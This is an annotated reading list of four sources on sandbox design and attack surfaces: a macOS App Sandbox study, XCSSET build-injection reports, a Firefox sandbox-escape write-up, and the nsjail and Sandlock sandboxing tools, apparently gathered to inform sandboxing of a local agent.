- ***State of the Sandbox: Investigating macOS Application Security* (WPES 2019, DOI 10.1145/3338498.3358654)** — an empirical study of App Sandbox usage among shipping applications; the data behind "how wide are real profiles actually written."
- **Trend Micro's XCSSET technical briefings and follow-up reports / MITRE ATT&CK S0658** — the technical details of build-time injection (the evolution of the `project.pbxproj` injection methods, CocoaPods integration-script poisoning, the T1195.001 classification); the best reference for the write-surface risk of a local Agent.
- **James Forshaw, *FF Sandbox Escape (CVE-2020-12388)*, Project Zero, June 2020** — the failure mode of restricted token + default DACL; read it to learn that beyond "narrowing the token" you must also govern object creation.
- **The nsjail repository (`google/nsjail`) and Sandlock's documentation (`sandlock.io`, `github.com/multikernel/sandlock`)** — two generations of wrapper paradigms as paired specimens: the cfg-driven one-shot sandbox, versus the declarative policy object with Landlock push-down, user-space notification, and reverse policy generation via `learn`.
